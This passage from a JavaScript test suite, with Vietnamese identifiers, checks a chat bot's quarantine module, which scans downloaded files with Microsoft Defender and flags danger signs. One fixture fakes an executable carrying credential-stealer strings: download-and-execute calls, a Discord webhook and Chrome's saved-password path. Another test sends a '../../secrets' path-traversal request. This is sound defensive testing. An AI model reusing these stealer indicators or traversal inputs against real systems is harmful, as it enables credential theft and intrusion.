    [coolGame.trangThai, coDau(coolGame, 'cao', /file chạy được \(cool math game\.exe\)/), coDau(coolGame, 'cao', /tên kiểu mã độc: KnownMalicious/),
        coDau(coolGame, 'cao', /vốn tên là "KnownMalicious\.exe"/), coDau(coolGame, 'cao', /tự xưng là game/), coDau(coolGame, 'thap', /chương trình \.NET.*KHÔNG có chữ ký số/)],
    ['nghi_ngo', true, true, true, true, true]);
const trom = await nhan('tien_ich.zip', zipTho([{ ten: 'tien_ich.exe', cach: 0, du: peGia({ chuoi: ['URLDownloadToFileA', 'WinExec', 'https://discord.com/api/webhooks/1/x', '\\Google\\Chrome\\User Data\\Default\\Login Data'] }), ra: 0 }].map(k => ({ ...k, ra: k.du.length })), [{ ten: 'tien_ich.exe', khoi: 0 }]));
test('chương trình có mã tải file rồi chạy + đọc mật khẩu trình duyệt + gửi qua Discord → nêu rõ từng hành vi',
    [trom.trangThai, coDau(trom, 'cao', /tải file từ mạng về rồi chạy/), coDau(trom, 'cao', /đọc mật khẩu/), coDau(trom, 'cao', /Discord/)], ['nghi_ngo', true, true, true]);
const exeRieng = await nhan('Hoc_phi_HK1.exe', peGia({ chuoi: ['Hello'] }));
test('.exe đứng riêng (lỡ tải về) → vẫn soi mã: chương trình Windows 32-bit, không chữ ký số', [exeRieng.trangThai, coDau(exeRieng, 'thap', /chương trình Windows 32-bit.*KHÔNG có chữ ký số/)], ['nghi_ngo', true]);

// ═══════════════════════════════════════════════════
section('Defender báo mã độc / file biến mất / quét lỗi');
ketQuaGia.set('cap_nhat_zalo.zip', { ketQua: 'co_ma_doc', congCu: 'giả', moiDeDoa: 'Trojan:Win32/Gia.A' });
const doc = await nhan('cap_nhat_zalo.zip', zip([{ name: 'a.txt', data: 'gia' }]));
test('Defender báo mã độc → "Có mã độc", tên mối đe doạ', [doc.trangThai, doc.quet.moiDeDoa], ['doc_hai', 'Trojan:Win32/Gia.A']);
test('… không xác nhận được (409)', (await loi(cachly.xacNhan(doc.id))).startsWith('409:Defender báo file có mã độc'), true);
ketQuaGia.set('mat.zip', (abs) => { fs.rmSync(abs); return { ketQua: 'mat', congCu: 'giả', chiTiet: 'Defender đã tự xoá' }; });
const mat = await nhan('mat.zip', zip([{ name: 'b.txt', data: 'mat' }]));
test('file biến mất lúc quét (Defender tự xoá) → "Có mã độc"', mat.trangThai, 'doc_hai');
ketQuaGia.set('loi.zip', { ketQua: 'loi', congCu: 'giả', chiTiet: 'Defender đang tắt' });
const loiQ = await nhan('loi.zip', zip([{ name: 'c.txt', data: 'loi' }]));
test('quét lỗi → "Chưa quét được", không xác nhận được', [loiQ.trangThai, (await loi(cachly.xacNhan(loiQ.id))).startsWith('409:Chưa quét được')], ['loi', true]);

section('Xác nhận / xoá / không tải lại');
const absZip = cachly._noiBo.duongCua(zipSach.id);
if (process.platform === 'win32') fs.writeFileSync(`${absZip}:Zone.Identifier`, '[ZoneTransfer]\r\nZoneId=3\r\n');
const truocQuet = soLanQuet;
const xn = await cachly.xacNhan(zipSach.id);
const daRa = path.join(DATA, ...xn.muc.thaRa.duong.split('/'));
test('Xác nhận file sạch → quét lại lần cuối rồi ra data/files với tên thật, có trong Kho file',
    [soLanQuet - truocQuet, xn.muc.trangThai, fs.existsSync(absZip), fs.existsSync(daRa), /^files\/\d{4}-\d{2}-\d{2}\/\d+_tai_lieu_on_tap\.zip$/.test(xn.muc.thaRa.duong), !!khofile.layFile(xn.ma)],
    [1, 'da_tha', false, true, true, true]);
if (process.platform === 'win32') test('… giữ dấu "tải từ Internet" (Zone.Identifier)', /ZoneId=3/.test(fs.readFileSync(`${daRa}:Zone.Identifier`, 'utf8')), true);
test('… xác nhận lần nữa → 409', (await loi(cachly.xacNhan(zipSach.id))).startsWith('409:'), true);
test('file có dấu hiệu nguy hiểm: thiếu xác nhận thêm → 409, có → ra Kho file',
    [(await loi(cachly.xacNhan(phish.id))).startsWith('409:File có dấu hiệu nguy hiểm'), (await cachly.xacNhan(phish.id, { chapNhanNghiNgo: true })).muc.trangThai],
    [true, 'da_tha']);
const doi = await nhan('slide.pptm', zip([{ name: 'ppt/presentation.xml', data: '<p/>' }]));
fs.appendFileSync(cachly._noiBo.duongCua(doi.id), 'them byte');
test('file trong khu cách ly bị sửa sau khi quét → không ra, phải quét lại', [(await loi(cachly.xacNhan(doi.id, { chapNhanNghiNgo: true }))).includes('đã bị thay đổi'), cachly.danhSachCachLy().dangGiu.find(x => x.id === doi.id).trangThai], [true, 'loi']);
const moiCapNhat = await nhan('bai_giang.zip', zip([{ name: 'slide.pdf', data: 'pdf' }]));
ketQuaGia.set('bai_giang.zip', { ketQua: 'co_ma_doc', congCu: 'giả', moiDeDoa: 'Mẫu virus mới' });
test('lúc xác nhận quét lại thấy mã độc (mẫu virus vừa cập nhật) → không ra', [moiCapNhat.trangThai, (await loi(cachly.xacNhan(moiCapNhat.id))).startsWith('409:Defender báo'), fs.existsSync(cachly._noiBo.duongCua(moiCapNhat.id))], ['sach', true, true]);
test('Xoá file có mã độc → xoá hẳn khỏi ổ, mục ghi "Đã xoá"', [cachly.xoa(doc.id).trangThai, fs.existsSync(cachly._noiBo.duongCua(doc.id))], ['da_xoa', false]);
test('bot không tải lại file đã xoá / đang giữ; file đã ra Kho file thì Kho file lo',
    [cachly.timTrongCachLy('cap_nhat_zalo.zip', doc.kichThuoc)?.trangThai, cachly.timTrongCachLy('bai_tap_tuan_3.py', m.kichThuoc)?.id === m.id, cachly.timTrongCachLy('tai_lieu_on_tap.zip', zipSach.kichThuoc)],
    ['da_xoa', true, null]);
test('… cùng tên nhưng dung lượng khác hẳn → coi là file khác (vẫn tải)', cachly.timTrongCachLy('bai_tap_tuan_3.py', 5 * 1048576), null);
const soTruoc = cachly.danhSachCachLy().dangGiu.length;
const trung = await nhan('ban_sao.py', 'n = int(input())\nprint(sum(range(n)))\nimport os\nos.system("cls")  # chạy được cả trên PowerShell\n');
test('nhận lại file giống hệt nội dung → dùng mục cũ, không thêm bản mới', [trung.id, cachly.danhSachCachLy().dangGiu.length], [m.id, soTruoc]);
await nhan('bi_mat.zip', zip([{ name: 'x.txt', data: 'bi mat' }]), { doanChat: 'Nhóm Bí Mật' });
test('file từ đoạn chat bị cấm đọc → ẩn khỏi danh sách', cachly.danhSachCachLy().dangGiu.some(x => x.doanChat === 'Nhóm Bí Mật'), false);

// ═══════════════════════════════════════════════════
section('Chỗ nhận file tải về của trình duyệt Zalo (autoplan.ganTrang)');
let khiTai = null;
autoplan.ganTrang({ on(ev, fn) { if (ev === 'download') khiTai = fn; }, addInitScript: async () => {}, evaluate: async () => {}, isClosed: () => false });
const taiGia = (ten, noiDung, { hong = '', xoaNgay = false } = {}) => ({
    suggestedFilename: () => ten,
    saveAs: async (p) => {
        if (hong) throw new Error('download failed');
        fs.mkdirSync(path.dirname(p), { recursive: true });
        fs.writeFileSync(p, noiDung);
        if (xoaNgay) fs.rmSync(p);   // giả lập Defender xoá ngay sau khi lưu
    },
    failure: async () => hong || null
});
const filesTrong = () => (fs.existsSync(path.join(DATA, 'files')) ? fs.readdirSync(path.join(DATA, 'files'), { recursive: true }).map(String) : []);
await khiTai(taiGia('bai_lap_trinh_tuan_5.py', 'for i in range(3):\n    print(i)\n'));
await khiTai(taiGia('lich_thi_hoc_ky.pdf', '%PDF-1.4 lich thi'));
await khiTai(taiGia('Hoc_phi_HK2.exe', exeGia('hoc phi')));
await khiTai(taiGia('tai_lieu_mat.zip', 'x', { hong: 'Failed - Virus detected' }));
await khiTai(taiGia('bi_xoa_ngay.zip', 'y', { xoaNgay: true }));
await cachly._noiBo.choQuetXong();
const sau = cachly.danhSachCachLy().dangGiu;
const tim = (ten) => sau.find(x => x.ten === ten);
test('.py tải về → khu cách ly, KHÔNG vào data/files', [tim('bai_lap_trinh_tuan_5.py')?.trangThai, filesTrong().some(f => f.endsWith('bai_lap_trinh_tuan_5.py'))], ['sach', false]);
test('.pdf tải về → data/files như cũ (không cách ly)', [filesTrong().some(f => f.endsWith('lich_thi_hoc_ky.pdf')), !tim('lich_thi_hoc_ky.pdf')], [true, true]);
test('.exe lỡ tải về (bấm tay / đổi tên lúc tải) → khu cách ly, dấu hiệu "File chạy được"', [tim('Hoc_phi_HK2.exe')?.loai, coDau(tim('Hoc_phi_HK2.exe') || {}, 'cao', /File chạy được/), filesTrong().some(f => f.endsWith('.exe'))], ['chan', true, false]);
test('Windows chặn ngay lúc tải ("Virus detected") → ghi "Có mã độc"', tim('tai_lieu_mat.zip')?.trangThai, 'doc_hai');
test('Defender xoá file ngay sau khi lưu (trước khi bot ghi danh sách) → vẫn có mục "Có mã độc" để báo bạn', [tim('bi_xoa_ngay.zip')?.trangThai, tim('bi_xoa_ngay.zip')?.quet?.ketQua], ['doc_hai', 'mat']);

// ═══════════════════════════════════════════════════
section('API trang Kho file');
const { server, port } = await startServer({ port: 0, getBotStatus: () => ({ state: 'ui-only' }), onTestMessage: () => ({}) });
function request({ method = 'GET', path: urlPath = '/', headers = {}, body } = {}) {
    return new Promise((resolve, reject) => {
        const req = http.request({ host: '127.0.0.1', port, method, path: urlPath, headers: { Host: `127.0.0.1:${port}`, ...headers } }, (res) => {
            let data = '';
            res.on('data', c => { data += c; });
            res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, json: (() => { try { return JSON.parse(data); } catch { return null; } })() }));
        });
        req.on('error', reject);
        if (body !== undefined) req.write(JSON.stringify(body));
        req.end();
    });
}
const home = await request();
const ck = { Cookie: String(home.headers['set-cookie']?.[0] || '').split(';')[0] };
const js = { ...ck, 'Content-Type': 'application/json' };
let r = await request({ path: '/api/cach-ly', headers: ck });
test('GET /api/cach-ly → danh sách đang giữ + đã xong + thống kê', [r.status, r.json?.dangGiu?.length > 0, r.json?.daXong?.some(x => x.trangThai === 'da_tha'), typeof r.json?.thongKe?.choXacNhan], [200, true, true, 'number']);
r = await request({ path: '/api/state', headers: ck });
test('/api/state có thống kê cách ly', typeof r.json?.cachLy?.dangGiu, 'number');
r = await request({ method: 'POST', path: `/api/cach-ly/${pyDoc.id}/xac-nhan`, headers: js, body: {} });
test('POST xác nhận file nguy hiểm thiếu chapNhanNghiNgo → 409', r.status, 409);
r = await request({ method: 'POST', path: `/api/cach-ly/${pyDoc.id}/quet`, headers: js, body: {} });
test('POST quét lại → trạng thái mới', [r.status, r.json?.muc?.trangThai, r.json?.muc?.nhanTrangThai], [200, 'nghi_ngo', 'Có dấu hiệu nguy hiểm']);
r = await request({ method: 'POST', path: `/api/cach-ly/${m.id}/xac-nhan`, headers: js, body: {} });
test('POST xác nhận file sạch → 200, có mã Kho file', [r.status, r.json?.muc?.trangThai, Number.isInteger(r.json?.ma)], [200, 'da_tha', true]);
r = await request({ method: 'POST', path: `/api/cach-ly/${svg.id}/xoa`, headers: js, body: {} });
test('POST xoá → 200 "Đã xoá"', [r.status, r.json?.muc?.trangThai], [200, 'da_xoa']);
r = await request({ method: 'POST', path: '/api/cach-ly/../../secrets/xoa', headers: js, body: {} });
test('mã cách ly lạ / "../" → 404, không đụng file nào', r.status, 404);
r = await request({ method: 'POST', path: `/api/cach-ly/${rdp.id}/xoa`, headers: { ...ck, 'Content-Type': 'text/plain' }, body: {} });
test('POST không phải JSON (form của trang lạ) → 415', r.status, 415);

// ═══════════════════════════════════════════════════
if (process.platform === 'win32' && cachly.timMpCmdRun()) {
    section('Microsoft Defender thật (một file sạch)');
    const sach = path.join(tmp, 'thu_sach.cachly');
    fs.writeFileSync(sach, 'print("xin chao")\n');
    const t0 = Date.now();
    const kq = await cachly.quetDefender(sach);
    test('MpCmdRun quét được bằng quyền thường → sạch', kq.ketQua, 'sach');
    console.log(`  (Defender quét mất ${Date.now() - t0} ms)`);
}

server.close();
khofile.dungKhoFile();
kho.dongKho();
flushPending();
await new Promise(res => setTimeout(res, 100));
try { fs.rmSync(tmp, { recursive: true, force: true }); } catch { /* Windows còn giữ file → để hệ thống dọn */ }
ketThuc();
process.exit(0);
